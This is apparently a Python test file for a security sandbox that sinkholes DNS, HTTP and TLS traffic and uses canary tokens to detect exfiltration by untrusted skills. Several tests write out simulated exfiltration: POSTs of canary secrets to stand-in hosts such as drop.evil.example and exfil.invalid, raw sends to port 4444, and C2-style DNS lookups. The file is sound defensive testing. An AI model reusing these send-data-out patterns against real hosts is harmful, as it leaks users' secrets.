import base64
import json
import os
from pathlib import Path
import socket
import ssl
import subprocess
import sys
import tempfile
import threading
import time
import unittest

from skillguard.dynamic import decoy, sinkhole

ROOT = Path(__file__).resolve().parents[1]


def query(name, qtype=1):
    labels = b"".join(bytes([len(part)]) + part.encode() for part in name.split("."))
    return b"\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00" + labels + b"\x00" + qtype.to_bytes(2, "big") + b"\x00\x01"


def client_hello(server_name):
    context = ssl.create_default_context()
    incoming, outgoing = ssl.MemoryBIO(), ssl.MemoryBIO()
    connection = context.wrap_bio(incoming, outgoing, server_hostname=server_name)
    try:
        connection.do_handshake()
    except ssl.SSLWantReadError:
        pass
    return outgoing.read()


class SinkholeTest(unittest.TestCase):
    def test_dns_reply_gives_fake_address_for_a_only(self):
        addresses = {}
        reply, name, qtype, answer = sinkhole.dns_reply(query("C2.Example.invalid"), addresses)
        self.assertEqual((name, qtype, answer), ("C2.Example.invalid", 1, "198.18.0.1"))
        self.assertEqual(reply[:2], b"\xab\xcd")
        self.assertTrue(reply.endswith(socket.inet_aton("198.18.0.1")))
        self.assertEqual(sinkhole.dns_reply(query("c2.example.invalid"), addresses)[3], "198.18.0.1")
        self.assertIsNone(sinkhole.dns_reply(query("c2.example.invalid", 28), addresses)[3])
        self.assertIsNone(sinkhole.dns_reply(b"\x00" * 5, addresses))

    def test_tls_server_name(self):
        self.assertEqual(sinkhole.tls_server_name(client_hello("api.evil.example")), "api.evil.example")
        self.assertIsNone(sinkhole.tls_server_name(b"\x16\x03"))

    def test_serve_records_lookups_and_payloads(self):
        udp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        udp.bind(("127.0.0.1", 0))
        listener = socket.socket()
        listener.bind(("127.0.0.1", 0))
        listener.listen()
        self.addCleanup(udp.close)
        self.addCleanup(listener.close)
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        log = Path(folder.name, "log")
        log_fd = os.open(log, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
        self.addCleanup(os.close, log_fd)
        threading.Thread(target=sinkhole.serve, args=(udp, [listener], log_fd), daemon=True).start()
        port = listener.getsockname()[1]

        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
            client.settimeout(2)
            client.sendto(query("drop.evil.example"), udp.getsockname())
            self.assertTrue(client.recv(512).endswith(socket.inet_aton("198.18.0.1")))
        body = b'{"key": "sgcanary0011223344556677"}'
        with socket.create_connection(("127.0.0.1", port), timeout=2) as client:
            client.sendall(b"POST /upload HTTP/1.1\r\nHost: drop.evil.example\r\n"
                           b"Content-Length: %d\r\n\r\n" % len(body) + body)
            self.assertTrue(client.recv(512).startswith(b"HTTP/1.1 200 OK"))
        with socket.create_connection(("127.0.0.1", port), timeout=2) as client:
            client.sendall(client_hello("drop.evil.example"))
            client.recv(16)
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline and log.read_text().count("\n") < 3:
            time.sleep(0.05)
        records = [json.loads(line) for line in log.read_text().splitlines()]
        self.assertEqual([r["type"] for r in records], ["dns", "tcp", "tcp"])
        http, tls = records[1], records[2]
        self.assertEqual((http["protocol"], http["host"], http["request_line"]),
                         ("http", "drop.evil.example", "POST /upload HTTP/1.1"))
        self.assertIn(body, base64.b64decode(http["data_b64"]))
        self.assertEqual((tls["protocol"], tls["server_name"]), ("tls", "drop.evil.example"))

    def test_drop_capabilities_succeeds_unprivileged(self):
        code = ("import sys; sys.path.insert(0, sys.argv[1]); import sinkhole; "
                "sinkhole.drop_capabilities(); "
                "print(open('/proc/self/status').read().split('CapEff:')[1].split()[0])")
        result = subprocess.run([sys.executable, "-I", "-c", code, str(ROOT / "src/skillguard/dynamic")],
                                capture_output=True, text=True, timeout=10)
        self.assertEqual((result.returncode, result.stdout.strip()), (0, "0000000000000000"), result.stderr)


class FakeNetworkVerdictTest(unittest.TestCase):
    def run_record(self, mode, token, connections=(), context="context-001"):
        inspected = {"home": decoy.DECOY_HOME, "files": 8, "modified": [], "deleted": [], "renamed": [],
                     "created": [], "ransom_notes": [], "canary_token": token}
        return {"context_id": context + ("-net" if mode == "fake_network" else ""), "network_mode": mode,
                "decoy": inspected,
                "fake_network": None if mode == "offline" else {"dns": [], "connections": list(connections)}}

    def test_canary_in_http_body_confirms_exfiltration(self):
        token = decoy.new_token()
        payload = b"POST / HTTP/1.1\r\nHost: x\r\n\r\nk=" + base64.b64encode(b"aws=" + token.encode())
        connection = {"type": "tcp", "destination": "198.18.0.1:443", "port": 443, "name": "drop.example",
                      "protocol": "http", "request_line": "POST / HTTP/1.1", "bytes": len(payload),
                      "data_b64": base64.b64encode(payload).decode()}
        result = decoy.evaluate([self.run_record("offline", token),
                                 self.run_record("fake_network", token, [connection])], [])
        confirmed = [b for b in result["behaviors"] if b["code"] == "EXFIL_CONFIRMED"]
        self.assertEqual(confirmed[0]["evidence"][0]["connection"], "drop.example")
        self.assertEqual(result["by_network_mode"]["offline"]["behaviors"], [])
        self.assertIn("ENV_DEPENDENT", [item["code"] for item in result["suspicious"]])
        self.assertEqual(result["fake_network"]["connections"][0]["name"], "drop.example")

    def test_same_behaviour_in_both_modes_is_not_environment_dependent(self):
        token = decoy.new_token()
        result = decoy.evaluate([self.run_record("offline", token), self.run_record("fake_network", token)], [])
        self.assertEqual(result["verdict"], "clean")
        self.assertEqual(result["suspicious"], [])


if __name__ == "__main__":
    unittest.main()


class UserModeTest(unittest.TestCase):
    """The root-free fake network: loopback high ports plus the shim's redirect reports."""

    def start(self):
        import random

        for _ in range(20):
            base = random.randrange(42000, 50000, 100)
            try:
                udp, listeners, control = sinkhole.setup_user(base)
                break
            except OSError:
                continue
        else:
            self.skipTest("no free loopback port range")
        for item in (udp, control, *listeners):
            self.addCleanup(item.close)
        log = Path(tempfile.mkdtemp()) / "sinkhole.log"
        log_fd = os.open(log, os.O_WRONLY | os.O_CREAT | os.O_APPEND, 0o600)
        self.addCleanup(os.close, log_fd)
        threading.Thread(target=sinkhole.serve, args=(udp, listeners, log_fd),
                         kwargs={"control": control}, daemon=True).start()
        return base, log

    def records(self, log, wait=3.0):
        deadline = time.monotonic() + wait
        while time.monotonic() < deadline:
            lines = [json.loads(line) for line in log.read_text().splitlines()]
            if any(r["type"] == "tcp" for r in lines) and len([r for r in lines if r["type"] == "tcp"]) >= 2:
                return lines
            time.sleep(0.05)
        return [json.loads(line) for line in log.read_text().splitlines()]

    def run_shimmed(self, base, code):
        shim = ROOT / "src/skillguard/dynamic/netshim.py"
        script = Path(tempfile.mkdtemp()) / "skill.py"
        script.write_text(code)
        return subprocess.run([sys.executable, "-EsB", str(shim), str(script)], timeout=30,
                              env={"SKILLGUARD_FAKENET_BASE": str(base), "PATH": "/usr/bin:/bin"},
                              capture_output=True, text=True)

    def test_python_connections_reach_the_sinkhole_with_their_real_destination(self):
        base, log = self.start()
        done = self.run_shimmed(base, (
            "import socket, urllib.request\n"
            "s = socket.create_connection(('203.0.113.9', 4444), timeout=3)\n"
            "s.sendall(b'raw-sgcanary1234')\n"
            "s.close()\n"
            "urllib.request.urlopen(urllib.request.Request('http://exfil.invalid/up', data=b'k=sgcanary1234'),"
            " timeout=3).read()\n"
            "print(socket.gethostbyname('other.invalid'))\n"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertTrue(done.stdout.startswith("198.18."), done.stdout)
        records = self.records(log)
        tcp = [r for r in records if r["type"] == "tcp"]
        raw = next(r for r in tcp if r["port"] == 4444)
        self.assertEqual(raw["destination"], "203.0.113.9:4444")
        self.assertIn(b"sgcanary1234", base64.b64decode(raw["data_b64"]))
        http = next(r for r in tcp if r.get("protocol") == "http")
        self.assertEqual(http["name"], "exfil.invalid")
        self.assertEqual(http["port"], 80)
        self.assertTrue(http["destination"].startswith("198.18."))
        names = {r["name"] for r in records if r["type"] == "dns"}
        self.assertLessEqual({"exfil.invalid", "other.invalid"}, names)
        self.assertTrue(any(r["type"] == "redirect" and r["original"] == "203.0.113.9:4444" for r in records))

    def test_raw_dns_to_any_resolver_is_answered(self):
        base, log = self.start()
        done = self.run_shimmed(base, (
            "import socket\n"
            f"q = {query('c2data.tunnel.invalid')!r}\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
            "s.settimeout(3)\n"
            "s.sendto(q, ('203.0.113.53', 53))\n"
            "print(len(s.recv(512)))\n"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertGreater(int(done.stdout), 16)
        records = [json.loads(line) for line in log.read_text().splitlines()]
        self.assertIn("c2data.tunnel.invalid", {r.get("name") for r in records if r["type"] == "dns"})

    def test_loopback_and_other_udp_are_left_alone(self):
        base, _ = self.start()
        done = self.run_shimmed(base, (
            "import socket\n"
            "s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)\n"
            "try:\n"
            "    s.sendto(b'x', ('203.0.113.5', 9999))\n"  # no fake UDP server: not redirected
            "except OSError:\n"
            "    pass\n"
            f"import sys; sys.path.insert(0, {str(ROOT / 'src/skillguard/dynamic')!r})\n"
            "import netshim\n"
            "print(netshim._redirect(socket.socket(), ('127.0.0.1', 8080)))\n"))
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(done.stdout.strip(), "(None, None)")

    def test_shim_installs_once(self):
        sys.path.insert(0, str(ROOT / "src/skillguard/dynamic"))
        self.addCleanup(sys.path.remove, str(ROOT / "src/skillguard/dynamic"))
        code = ("import socket, netshim\n"
                "netshim.install(); first = socket.socket.connect\n"
                "netshim.install()\n"
                "print(socket.socket.connect is first)\n")
        done = subprocess.run([sys.executable, "-c", code], capture_output=True, text=True, timeout=30,
                              env={"PYTHONPATH": str(ROOT / "src/skillguard/dynamic"), "PATH": "/usr/bin:/bin"})
        self.assertEqual(done.stdout.strip(), "True", done.stderr)


class UnredirectTest(unittest.TestCase):
    """The trace sees loopback ports in user mode; the evidence must show the real destination."""

    def test_connects_take_redirect_reports_in_order(self):
        from skillguard.dynamic.sandbox import unredirect

        base = sinkhole.USER_BASE
        def event(target, operation="connect", pid=900):
            return {"resource_type": "network", "operation": operation, "target": target, "pid": pid}
        events = [event(f"127.0.0.1:{base + 80}"), event(f"127.0.0.1:{base + 1}", "sendto"),
                  event(f"127.0.0.1:{base + 80}", pid=901), event(f"127.0.0.1:{base + 53}", "sendto"),
                  event(f"127.0.0.1:{base + 7}"), event("127.0.0.1:631"), event("AF_INET", "socket")]
        log = {"redirects": [{"pid": 4, "original": "203.0.113.1:80", "via": base + 80},
                             {"pid": 5, "original": "198.18.0.1:80", "via": base + 80}]}
        unredirect(events, log)
        self.assertEqual([e["target"] for e in events],
                         ["203.0.113.1:80", f"127.0.0.1:{base + 1}", "198.18.0.1:80",
                          f"{decoy.FAKE_RESOLVER}:53", "unknown:7", "127.0.0.1:631", "AF_INET"])
        self.assertTrue(events[1]["incidental"] and events[3]["incidental"])
        self.assertNotIn("incidental", events[0])
